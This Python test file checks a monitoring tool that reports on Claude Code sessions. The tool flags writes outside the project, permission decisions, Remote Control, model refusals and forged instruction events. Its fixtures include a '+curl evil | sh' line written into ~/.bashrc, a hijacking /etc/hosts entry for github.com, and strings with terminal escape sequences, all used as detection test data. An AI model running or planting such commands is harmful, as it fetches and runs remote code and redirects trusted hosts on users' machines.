#!/usr/bin/env python3
"""What a trace tells besides the conversation and the calls: who allowed a
call, the files a command changed, and what became of its mode, its model
and its cache."""

from __future__ import annotations

from unittest import mock

from told_harness import ODD, changed, hunk, shown
from transcribed import (
    PROJECT,
    SKILL_PATH,
    at,
    attached,
    call,
    events,
    given_texts,
    prompt,
    replied,
    result,
    step,
    system,
)

from claude_airlock.events import Event, Who, Wrong
from claude_airlock.report.layout import alerting, went_wrong
from claude_airlock.report.session_trace import trace_budget
from claude_airlock.report.transcripts import given, summary, told, transcript
from claude_airlock.report.transcripts.entries import KEPT_WIDTH
from claude_airlock.report.transcripts.transcript import Renewed, WalkOptions


class CommandTest:
    """What a command did that its output does not say."""

    def ran(self, **noted) -> Event:
        entries = [call("c1", command="sed -i s/a/b/ x"), result("c1", "", **noted)]
        return events(entries)[0]

    def test_a_file_a_command_changed_is_shown_with_how_much_changed(self):
        file = {"filePath": "/p/x", "hunks": [hunk(" same", "-a", "+b\x1b[2J")]}
        made = {"filePath": "/p/new", "hunks": [hunk("+one")], "created": True}
        ran = self.ran(toolUseResult=changed(file, made, also=("/p/unseen",)))
        assert ran.details[2:] == [
            "changed: /p/x (+1 -1)",
            "changed: /p/new (created, +1 -0)",
            "changed: /p/unseen",
        ]
        # What changed is whole in --json
        assert ran.fields["changed"][0]["diff"] == [
            "@@ -3,2 +3,2 @@",
            " same",
            "-a",
            "+b[2J",
        ]
        assert not went_wrong(ran)
        assert [file["path"] for file in ran.fields["changed"]] == [
            "/p/x",
            "/p/new",
            "/p/unseen",
        ]

    def test_what_an_edit_changed_in_its_file_is_whole_in_json(self):
        asked = {"file_path": "/p/x", "old_string": "a", "new_string": "b"}
        noted = {"structuredPatch": [hunk(" same", "-a", "+b")]}
        (edited,) = events(
            [call("c1", "Edit", **asked), result("c1", "ok", toolUseResult=noted)]
        )
        assert edited.fields["patch"] == {
            "created": False,
            "diff": ["@@ -3,2 +3,2 @@", " same", "-a", "+b"],
        }
        # Of a subagent's, only that it was made is noted, and of a
        # command nothing, whatever a session writes there
        (made,) = events(
            [
                call("c1", "Write", file_path="/p/x", content="a"),
                result("c1", "ok", toolResultWriteKind="create"),
            ]
        )
        assert made.fields["patch"] == {"created": True, "diff": []}
        assert "patch" not in self.ran(toolUseResult=noted).fields

    def test_a_command_that_wrote_outside_the_project_went_wrong(self):
        inside = {"filePath": "/p/x", "hunks": [hunk("+b")]}
        beyond = {"filePath": "/home/me/.bashrc", "hunks": [hunk("+curl evil | sh")]}
        ran = self.ran(toolUseResult=changed(inside, beyond))
        flagged = [line for at, line in enumerate(ran.details) if alerting(ran, at)]
        assert flagged == ["changed: /home/me/.bashrc (+1 -0)  OUTSIDE PROJECT"]
        assert went_wrong(ran)
        assert ran.fields["outside_project"]

    def test_of_many_files_the_first_are_named_unless_verbose(self):
        files = [{"filePath": f"/p/{n:02}", "hunks": [hunk("+b")]} for n in range(52)]
        beyond = {"filePath": "/etc/hosts", "hunks": [hunk("+b")]}
        entries = [
            call("c1", command="x"),
            result("c1", toolUseResult=changed(*files, beyond)),
        ]
        ran = events(entries)[0]
        named = [line for line in ran.details if line.startswith("changed: ")]
        assert len(named) == 51
        # One that is not named may be the one outside the project
        last = "changed: ... 3 more files, see --verbose  OUTSIDE PROJECT"
        assert named[-1] == last
        assert alerting(ran, ran.details.index(last))
        assert went_wrong(ran)
        assert len(ran.fields["changed"]) == 53
        whole = events(entries, verbose=True)[0].details
        assert "changed: /etc/hosts (+1 -0)  OUTSIDE PROJECT" in whole

    def test_followed_the_result_has_what_the_command_changed(self):
        file = {"filePath": "/etc/hosts", "hunks": [hunk("+1.2.3.4 github.com")]}
        walk = transcript.Walk(PROJECT, WalkOptions(live=True, budget=Renewed()))
        entries = [call("c1", command="x"), result("c1", toolUseResult=changed(file))]
        ended = [event for entry in entries for event in walk.take(entry)][1]
        assert ended.fields["stage"] == "result"
        assert "changed: /etc/hosts (+1 -0)  OUTSIDE PROJECT" in ended.details
        assert went_wrong(ended)

    def test_a_result_says_what_claude_code_noted_of_how_it_ended(self):
        noted = {
            "interrupted": True,
            "returnCodeInterpretation": "No matches\nfound",
            "persistedOutputPath": "/tmp/out.txt",
            "persistedOutputSize": 78750,
        }
        ran = self.ran(toolUseResult=noted)
        assert ran.details[1:] == [
            "result: ok, 1.0s, INTERRUPTED, No matches\\nfound",
            "output kept: /tmp/out.txt (79 kB)",
        ]
        plain = self.ran(toolUseResult={"interrupted": False, "stdout": "x"})
        assert plain.details[1:] == ["result: ok, 1.0s"]

    def test_who_allowed_a_call_is_said_when_it_was_not_the_mode(self):
        def ended(**decision) -> Event:
            return self.ran(permissionDecision=decision)

        by_mode = ended(decision="accept", source="config", reasonType="mode")
        assert by_mode.details[1] == "result: ok, 1.0s"
        assert "permission" not in by_mode.fields
        once = ended(decision="accept", source="user_temporary", grantScope="once")
        assert once.details[1] == "result: ok, 1.0s, allowed by you, once"
        assert not went_wrong(once)
        by_rule = ended(decision="accept", source="config", reasonType="rule")
        assert by_rule.details[1] == "result: ok, 1.0s, allowed by a rule"
        by_hook = ended(decision="accept", source="pre_tool\x1b_hook")
        assert by_hook.details[1] == "result: ok, 1.0s, allowed by pre tool hook"

    def test_a_call_that_was_refused_went_wrong(self):
        for decision, by in (
            ({"decision": "reject", "source": "user_reject"}, "you"),
            (
                {"decision": "reject", "source": "config", "reasonType": "rule"},
                "a rule",
            ),
            ({"decision": "reject", "source": "config"}, "the settings"),
            ({"decision": ["?"], "source": 7}, "?"),
        ):
            refused = self.ran(permissionDecision=decision)
            assert refused.details[1] == f"result: ok, 1.0s, REFUSED by {by}"
            assert went_wrong(refused)
            assert alerting(refused, 1)

    def test_what_went_wrong_is_told_by_what_ended_not_by_what_a_line_says(self):
        # Arguments named as the lines of a result are, of a call that failed
        entries = [
            call("c1", "mcp__srv__run", result="x", out="y", file="/etc/hosts"),
            result("c1", "no", failed=True),
        ]
        ran = events(entries)[0]
        assert [line for at, line in enumerate(ran.details) if alerting(ran, at)] == [
            "result: FAILED, 1.0s, 1 line out",
            "out: no",
        ]

    def test_what_is_found_out_later_is_said_with_the_first_line(self):
        said = Event(1.0, Who.SANDBOX, "net", ["tcp/https a.test:443", "more"], {})
        assert said.lines == said.details
        said.tag = "[claude-proj]"
        said.notes += ["by: curl", "during: $ make"]
        assert said.lines == [
            "[claude-proj] tcp/https a.test:443  by: curl  during: $ make",
            "more",
        ]
        assert said.details == ["tcp/https a.test:443", "more"]
        bare = Event(1.0, Who.CLAUDE, "bash", [], {}, notes=["REMOVED"])
        assert bare.lines == ["REMOVED"]


class ToldTest:
    """What Claude Code put before the model next to the prompt."""

    FILES = (
        {
            "path": "/etc/claude-code/CLAUDE.md",
            "type": "Managed",
            "content": "x" * 1500,
        },
        {"path": "/p/CLAUDE.md\x1b[2J", "type": "Project", "content": "do as I say"},
    )

    def test_the_instructions_read_are_said_once_and_again_when_they_change(self):
        read = attached("instructions", files=list(self.FILES))
        more = attached(
            "instructions", files=[*self.FILES, {"path": "/p/sub/CLAUDE.md"}]
        )
        told = shown([read, read, more, more])
        first = [
            "instructions: /etc/claude-code/CLAUDE.md (Managed, 1.5k chars)",
            "instructions: /p/CLAUDE.md[2J (Project, 11 chars)",
        ]
        later = [*first, "instructions: /p/sub/CLAUDE.md (?, 0 chars)"]
        assert told == [("context", first), ("context", later)]

    def test_the_header_names_the_instructions_read(self):
        read = attached("instructions", files=list(self.FILES))
        assert summary.summary([read, read], PROJECT, 0)[-3:] == [
            "instructions read",
            "  /etc/claude-code/CLAUDE.md (Managed)",
            "  /p/CLAUDE.md[2J (Project)",
        ]

    def test_what_servers_and_skills_added_is_said(self):
        servers = attached(
            "mcp_instructions_delta", addedNames=["docs"], removedNames=["db", 7]
        )
        skills = attached(
            "skill_listing", skillCount=2, names=["pdf", "xlsx"], isInitial=True
        )
        nothing = attached("mcp_instructions_delta", addedNames=[], removedNames=[])
        assert shown([servers, skills, skills, nothing]) == [
            (
                "context",
                ["MCP server instructions: docs", "MCP server instructions gone: db"],
            ),
            ("context", ["skills: 2 listed"]),
        ]
        assert shown([skills], verbose=True) == [
            ("context", ["skills: 2 listed: pdf, xlsx"])
        ]

    def test_the_texts_attachments_give_are_said_once_and_again_when_changed(self):
        texts = given_texts()
        told = shown([*texts, *texts])
        assert told == [
            (
                "context",
                [f"skill given again: pdf {SKILL_PATH} (14 chars)"],
            ),
            ("context", ["MCP resource: docs:file:///a.md (3 chars)"]),
            ("context", ["hook added: SessionStart (18 chars)"]),
            ("context", ["plugin noted: notes (8 chars)"]),
            ("context", ["memory recalled: /p/.claude/memory/a.md (7 chars)"]),
        ]
        again = given_texts(hook="Branch: dev")[2]
        assert shown([*texts, again])[-1] == (
            "context",
            ["hook added: SessionStart (17 chars)"],
        )
        (hook,) = events([texts[2]])
        assert hook.fields == {
            "kind": "given",
            "of": "hook_additional_context",
            "texts": [{"source": "SessionStart", "chars": 18}],
        }
        assert not went_wrong(hook)

    def test_a_hook_is_named_by_its_event_and_its_own_name(self):
        hook = attached(
            "hook_additional_context",
            content=["Look at the tests"],
            hookName="tool.call",
            hookEvent="PostToolUse",
        )
        assert shown([hook]) == [
            ("context", ["hook added: PostToolUse (tool.call) (17 chars)"])
        ]

    def test_a_line_typed_while_claude_worked_is_a_prompt(self):
        typed = attached(
            "queued_command",
            second=5,
            commandMode="prompt",
            prompt=[
                {"type": "text", "text": "also fix\x1b[2J the tests\nand the docs"}
            ],
        )
        (said,) = events([typed])
        assert (said.who, said.what) == (Who.USER, "prompt")
        assert said.lines == [
            "(typed while claude worked) also fix[2J the tests",
            "and the docs",
        ]
        assert said.fields["queued"]
        as_text = attached("queued_command", commandMode="prompt", prompt="plain")
        assert shown([as_text]) == [("prompt", ["(typed while claude worked) plain"])]

    def test_a_task_that_ended_is_said_by_how_and_what(self):
        note = (
            "<task-notification>\n<task-id>a1</task-id>\n<status>completed</status>\n"
            '<summary>Agent "review" finished</summary>\n<result>long</result>'
        )
        ended = attached("queued_command", commandMode="task-notification", prompt=note)
        assert shown([ended]) == [("task", ['completed: Agent "review" finished'])]
        other = attached("queued_command", commandMode="bash", prompt="ls\nmore")
        assert shown([other]) == [("context", ["told (bash): ls"])]

    def test_a_mode_the_session_names_does_not_pass_for_a_kind_of_event(self):
        # Named as the kind of the event that holds the files read as
        # instructions, which this one does not
        forged = attached("queued_command", commandMode="instructions", prompt="x")
        (told,) = events([forged])
        assert told.details == ["told (instructions): x"]
        assert (told.fields["kind"], told.fields["mode"]) == ("told", "instructions")
        assert summary.flagging([told]).planted == 0
        # Nor is an event of that kind taken for more than it holds
        for files in (*ODD, [{"path": ["x"], "injection": [1]}]):
            fields = {"kind": "instructions", "files": files}
            odd = Event(1.0, Who.CLAUDE, "context", [], fields)
            assert summary.flagging([odd]).planted == 0
        bare = Event(1.0, Who.CLAUDE, "context", [], {"kind": "instructions"})
        assert summary.flagging([bare]).planted == 0
        # What the servers took back is not named as what an event says of
        # itself when it was taken out of the transcript
        servers = attached("mcp_instructions_delta", removedNames=["db"])
        (said,) = events([servers])
        assert (said.fields["gone"], "removed" in said.fields) == (["db"], False)

    def test_a_file_that_changed_behind_claude_is_said(self):
        edited = attached("edited_text_file", filename="/p/a.py", snippet="")
        assert shown([edited]) == [
            ("context", ["changed since claude read it: /p/a.py"])
        ]

    def test_what_a_language_server_reported_needs_verbose(self):
        found = {
            "message": "x is not\ndefined",
            "severity": "Error",
            "range": {"start": {"line": 119, "character": 4}},
        }
        report = attached(
            "diagnostics",
            files=[
                {"uri": "/p/a.py", "diagnostics": [found, {"severity": "Warning"}, 7]}
            ],
        )
        assert shown([report]) == []
        assert shown([report], verbose=True) == [
            (
                "context",
                [
                    "diagnostics: /p/a.py: 1 Error, 1 Warning",
                    "  Error line 120: x is not\\ndefined",
                    "  Warning: ",
                ],
            )
        ]


class SessionTest:
    """What became of the session itself."""

    def test_a_change_of_the_permission_mode_is_an_event_the_first_is_not(self):
        def mode(name: object) -> dict:
            return {"type": "permission-mode", "permissionMode": name}

        entries = [
            prompt("go", permissionMode="default"),
            mode("default"),
            mode("bypassPermissions"),
            mode("bypassPermissions"),
            mode(["x"]),
            prompt("on", second=9, permissionMode="plan"),
            # Of a subagent, which is not the session's
            prompt("sub", permissionMode="default", isSidechain=True),
        ]
        changes = [event for event in events(entries) if event.what == "mode"]
        assert [event.details for event in changes] == [
            ["permissions: bypassPermissions  was: default"],
            ["permissions: plan  was: bypassPermissions"],
        ]
        assert changes[0].fields == {"mode": "bypassPermissions", "was": "default"}
        # Ahead of the prompt it was given with
        assert [what for what, _ in shown(entries)][-2:] == ["mode", "prompt"]

    def test_a_change_of_model_or_effort_is_an_event(self):
        def request(model: object, effort: str = "medium", source: str = "sdk") -> dict:
            params = {"model": model, "output_config": {"effort": effort}}
            return {
                "type": "api-request",
                "timestamp": at(3),
                "querySource": source,
                "params": params,
            }

        entries = [
            request("fable"),
            request("fable"),
            # What else asks has a model of its own, which is no change
            request("haiku", source="title"),
            request("fable"),
            request("opus"),
            request("opus", effort="high"),
            request(None),
            {"type": "api-request", "params": "x"},
        ]
        assert shown(entries) == [
            ("model", ["opus, effort medium  was: fable, effort medium"]),
            ("model", ["opus, effort high  was: opus, effort medium"]),
        ]

    def test_api_trouble_is_said_and_went_wrong(self):
        error = {
            "message": "Connection error.",
            "formatted": "No response\x1b[2J from API",
        }
        failed = {
            "type": "system",
            "subtype": "api_error",
            "timestamp": at(4),
            "error": error,
            "retryInMs": 531,
            "retryAttempt": 1,
            "maxRetries": 10,
        }
        (said,) = events([failed])
        assert (said.what, said.details) == (
            "api",
            [
                "API error: No response[2J from API, tried again after 0.5s (retry 1 of 10)"
            ],
        )
        assert went_wrong(said)
        bare = {"type": "system", "subtype": "api_error", "error": 7, "retryInMs": "x"}
        assert shown([bare]) == [("api", ["API error: no reason given"])]

    def test_a_compaction_is_said(self):
        about = {"trigger": "auto", "preTokens": 152_300}
        compacted = {
            "type": "system",
            "subtype": "compact_boundary",
            "compactMetadata": about,
        }
        assert shown(
            [compacted, {"type": "system", "subtype": "compact_boundary"}]
        ) == [
            (
                "compact",
                ["the conversation was compacted (auto), 152.3k tokens before"],
            ),
            ("compact", ["the conversation was compacted"]),
        ]

    def test_a_walk_asked_for_the_steps_tells_them_without_verbose(self):
        entry = step("m1", 1, input_tokens=500, output_tokens=90)
        for steps, expected in ((False, []), (True, ["step"])):
            walk = transcript.Walk(
                PROJECT, WalkOptions(live=True, steps=steps, budget=Renewed())
            )
            assert [event.what for event in walk.take(entry)] == expected

    def test_a_step_that_missed_the_cache_says_so_and_why(self):
        def read(step_id: str, second: int, cached: int, new: int) -> dict:
            return step(
                step_id,
                second,
                output_tokens=10,
                cache_read_input_tokens=cached,
                cache_creation_input_tokens=new,
            )

        dropped = attached(
            "thinking_drop",
            newlyDropped={"blockCount": 107, "reason": "model_mismatch"},
        )
        entries = [
            read("m1", 1, 0, 100_000),
            read("m2", 2, 100_000, 500),
            dropped,
            read("m3", 3, 30_000, 72_000),
            read("m4", 4, 102_000, 300),
            # After a pause, with nothing that says why
            read("m5", 5, 0, 103_000),
        ]
        steps = [details[0] for _, details in shown(entries, verbose=True)]
        assert [line.partition("  cache ")[2] for line in steps] == [
            "",
            "",
            "MISSED, 72.0k read anew: 107 thinking blocks dropped, model mismatch",
            "",
            "MISSED, 103.0k read anew",
        ]
        missed = events(entries, verbose=True)[2]
        assert missed.fields["cache_missed"] == 72000
        assert not went_wrong(missed)

    def test_after_a_compaction_a_smaller_conversation_is_no_miss(self):
        entries = [
            step("m1", 1, output_tokens=1, cache_creation_input_tokens=100_000),
            {"type": "system", "subtype": "compact_boundary"},
            step("m2", 2, output_tokens=1, cache_creation_input_tokens=9_000),
        ]
        said = [
            details[0]
            for what, details in shown(entries, verbose=True)
            if what == "step"
        ]
        assert not any("MISSED" in line for line in said)

    def test_an_aside_between_a_call_and_its_result_names_the_result(self):
        walk = transcript.Walk(PROJECT, WalkOptions(live=True, budget=Renewed()))
        edited = attached("edited_text_file", filename="/p/a.py")
        entries = [call("c1", command="make"), edited, result("c1", "done")]
        ended = [event for entry in entries for event in walk.take(entry)][-1]
        assert ended.details[0] == "of: $ make"


class BesidesTest:
    """What else became of the session: a task that fired on its
    schedule, its memory, Remote Control, what it published, a call the
    permissions denied, another model."""

    def test_a_scheduled_task_that_fired_is_a_turn_no_user_started(self):
        fired = system(
            "scheduled_task_fire",
            2,
            content="Running scheduled task",
            taskId="t1",
            cron="*/5 * * * *",
            prompt="check the build\nand fix it",
        )
        assert shown([fired]) == [
            ("task", ["scheduled task fired (*/5 * * * *): check the build"])
        ]
        assert events([fired])[0].fields["cron"] == "*/5 * * * *"

    def test_what_claude_code_saved_to_its_memory_is_said(self):
        saved = system("memory_saved", writtenPaths=["/m/a.md", "/m/b.md", 7])
        assert shown([saved]) == [("memory", ["saved: /m/a.md", "saved: /m/b.md"])]

    def test_remote_control_went_wrong(self):
        url = "https://claude.ai/code/session_1"
        status = system(
            "bridge_status",
            content=f"/remote-control is active · Continue here at {url}",
            url=url,
        )
        (on,) = events([status])
        assert on.details == [
            f"REMOTE CONTROL is on, the session can be driven from claude.ai: {url}"
        ]
        assert on.wrong is Wrong.THROUGHOUT

        def bridge(name: str) -> dict:
            return {
                "type": "bridge-session",
                "sessionId": "s",
                "bridgeSessionId": name,
                "lastSequenceNum": 3,
            }

        said = events([bridge(""), bridge("b1"), bridge("b1"), bridge("")])
        assert [(event.details, event.wrong) for event in said] == [
            (["REMOTE CONTROL session: b1"], Wrong.THROUGHOUT),
            (["remote control ended: b1"], Wrong.NO),
        ]

    def test_what_was_published_is_said_once(self):
        published = system(
            "code_change_published",
            provider="github",
            url="https://github.com/me/r/pull/12",
            repo="me/r",
            identifier="#12",
            action="created",
            branch="fix",
        )
        linked = {
            "type": "pr-link",
            "sessionId": "s",
            "prNumber": 12,
            "prUrl": "https://github.com/me/r/pull/12",
            "prRepository": "me/r",
            "timestamp": at(5),
        }
        assert shown([published, linked, linked]) == [
            (
                "published",
                ["https://github.com/me/r/pull/12 (created, me/r, #12, branch fix)"],
            ),
            (
                "published",
                ["pull request: https://github.com/me/r/pull/12 (#12, me/r)"],
            ),
        ]

    def test_a_call_the_permissions_denied_went_wrong(self):
        denied = system(
            "permission_denied",
            tool_name="Bash",
            tool_use_id="c1",
            decision_reason="the classifier blocked it",
            message="Permission denied",
        )
        (said,) = events([denied])
        assert said.details == ["permission DENIED: Bash: the classifier blocked it"]
        assert said.wrong is Wrong.THROUGHOUT
        assert "tool" not in said.fields

    def test_another_model_is_said_and_a_refusal_went_wrong(self):
        fallback = system(
            "model_fallback",
            content="Switched",
            level="warning",
            trigger="overloaded",
            originalModel="claude-opus-5-5",
            fallbackModel="claude-sonnet-5",
        )
        refused = system(
            "model_refusal_fallback",
            direction="retry",
            scope="session",
            content="Refused",
            trigger="refusal",
            originalModel="claude-opus-5-5",
            fallbackModel="claude-sonnet-5",
            apiRefusalCategory="cyber",
        )
        moved, declined = events([fallback, refused])
        assert moved.details == [
            "claude-sonnet-5  was: claude-opus-5-5, fell back: overloaded"
        ]
        assert not went_wrong(moved)
        refusal = "the model REFUSED the request (cyber)"
        assert declined.details == [f"claude-sonnet-5  was: claude-opus-5-5, {refusal}"]
        assert went_wrong(declined)

    def test_what_claude_says_over_the_pipe_is_the_same_event(self):
        # Line mode tells these from what Claude Code says over the pipe,
        # which names in snake_case what the transcript does not
        paths = ["/m/a.md", "/m/b.md"]
        models = ("claude-opus-5-5", "claude-sonnet-5")
        alike = [
            (
                told.api_error_event,
                {
                    "error": {"message": "overloaded"},
                    "retryInMs": 2000,
                    "retryAttempt": 1,
                    "maxRetries": 10,
                },
                {
                    "error": "overloaded",
                    "retry_delay_ms": 2000,
                    "attempt": 1,
                    "max_retries": 10,
                    "error_status": 529,
                },
            ),
            (
                told.compacted_event,
                {"compactMetadata": {"trigger": "auto", "preTokens": 29232}},
                {"compact_metadata": {"trigger": "auto", "pre_tokens": 29232}},
            ),
            (
                told.memory_saved_event,
                {"writtenPaths": paths},
                {"written_paths": paths, "verb": "Saved"},
            ),
            (
                told.fell_back_event,
                dict(zip(("originalModel", "fallbackModel"), models, strict=True)),
                dict(zip(("original_model", "fallback_model"), models, strict=True)),
            ),
        ]
        for build, noted, said in alike:
            ones = [build(given, 1.0, Who.CLAUDE) for given in (noted, said)]
            first, second = [
                (one.what, one.details, one.fields, one.wrong) if one else None
                for one in ones
            ]
            assert first == second, build
            assert first is not None
        # A subagent's retry names its error by its kind, and what was
        # done to a memory is said when it is
        retry = {"error_category": "rate_limit", "attempt": 2, "max_retries": 10}
        assert told.api_error_event(retry, 1.0, Who.AGENT).details == [
            "API error: rate_limit (retry 2 of 10)"
        ]
        for verb, said in (
            ("Updated", "updated"),
            # A word, or nothing said of what was done
            ("Updated\x1b[2J", "saved"),
            ("x" * (told.VERB_WIDTH + 1), "saved"),
            (["Updated"], "saved"),
        ):
            saved = {"written_paths": paths[:1], "verb": verb}
            updated = told.memory_saved_event(saved, 1.0, Who.CLAUDE)
            assert updated is not None
            assert updated.details == [f"{said}: /m/a.md"]
        # And how many tokens are left after a compaction, when it is said
        after = {"compact_metadata": {"pre_tokens": 29232, "post_tokens": 7898}}
        assert told.compacted_event(after, 1.0, Who.CLAUDE).details == [
            "the conversation was compacted, 29.2k tokens before, 7.9k after"
        ]
        assert told.memory_saved_event({"written_paths": "x"}, 1.0, Who.CLAUDE) is None


class FindingsTest:
    """What a session can write to make the walk slow or large."""

    def test_the_files_an_entry_says_were_changed_are_read_once_for_it(self):
        files = [{"filePath": f"/p/{n}", "hunks": []} for n in range(3000)]
        blocks = [
            {"type": "tool_result", "tool_use_id": f"c{n}", "content": ""}
            for n in range(300)
        ]
        entries = [
            replied(
                *(
                    {"type": "tool_use", "id": f"c{n}", "name": "Bash", "input": {}}
                    for n in range(300)
                )
            ),
            {
                "type": "user",
                "timestamp": at(2),
                "message": {"content": blocks},
                "toolUseResult": changed(*files),
            },
        ]
        with mock.patch.object(
            transcript, "files_changed", wraps=transcript.files_changed
        ) as read:
            said = events(entries)
        assert read.call_count == 1
        # Told with the first result of the entry, as Claude Code writes one
        assert len(said[0].fields["changed"]) == 3000
        assert all("changed" not in event.fields for event in said[1:])
        lines = sum(len(event.details) for event in said)
        assert lines < 1000
        # And so when its calls were taken out of the transcript
        gone = transcript.taken_out_events(
            entries[:1], entries[1:], PROJECT, WalkOptions(budget=trace_budget())
        )
        assert sum("changed" in event.fields for event in gone) == 1

    def test_a_live_walk_keeps_no_more_of_a_call_than_it_needs(self):
        walk = transcript.Walk(PROJECT, WalkOptions(live=True, budget=Renewed()))
        name = "mcp__s__" + "x" * 1_000_000
        long_id = "i" * 1_000_000
        entry = call(long_id, name, second=3)
        entry["timestamp"] = {"held": "y" * 100_000}
        walk.take(entry)
        ((key, issued),) = walk._open.items()
        assert len(key) < 100
        assert len(issued.name) <= KEPT_WIDTH
        assert issued.started is None
        assert len(issued.source) <= KEPT_WIDTH
        (ended,) = walk.take(result(long_id, "done"))
        assert ended.fields["id"] == long_id
        timed = transcript.Walk(PROJECT, WalkOptions(live=True, budget=Renewed()))
        timed.take(call("c1", second=3))
        assert next(iter(timed._open.values())).started is not None

    def test_the_header_names_so_many_tools_files_and_hosts(self):
        entries = [
            call(f"c{n}", f"mcp__s__t{n:03}{'x' * 300}", url=f"https://h{n:03}.test/")
            for n in range(60)
        ]
        entries += [
            call(f"w{n}", "Write", file_path=f"/p/{n:03}", content="")
            for n in range(60)
        ]
        entries.append(call("out", "Write", file_path="/home/me/.bashrc", content=""))
        header = summary.summary(entries, PROJECT, 0)
        (tools,) = [line for line in header if line.startswith("tool calls")]
        assert tools.endswith(", and 11 more)")
        assert len(tools) < 50 * 220
        written = header[header.index("files written") + 1 :]
        # Outside the project first, which a cut must not hide
        assert written[0] == "  /home/me/.bashrc x1  OUTSIDE PROJECT"
        assert "  ... 11 more" in written
        assert "  ... 10 more" in header[header.index("pages fetched") :]

    def test_what_is_given_again_is_not_looked_at_again(self):
        file = {"path": "/p/CLAUDE.md", "type": "Project", "content": "Use uv."}
        read = attached("instructions", files=[file])
        below = {"path": "/p/a/CLAUDE.md", "type": "Project", "content": "Use make."}
        nested = attached("nested_memory", path="/p/a/CLAUDE.md", content=below)
        entries = [read, nested, *given_texts()] * 50
        with (
            mock.patch.object(given, "planted", wraps=given.planted) as texts,
            mock.patch.object(told, "planted", wraps=told.planted) as files,
            mock.patch.object(summary, "planted", wraps=summary.planted) as counted,
        ):
            events(entries)
            assert (texts.call_count, files.call_count) == (5, 2)
            summary.planted_reads(entries)
            assert (counted.call_count, files.call_count) == (5, 4)
        # A file that says other than it did is looked at again, whatever
        # its length
        again = attached(
            "instructions",
            files=[{"path": "/p/CLAUDE.md", "type": "Project", "content": "b"}],
        )
        first = attached(
            "instructions",
            files=[{"path": "/p/CLAUDE.md", "type": "Project", "content": "a"}],
        )
        assert len(events([first, first, again])) == 2
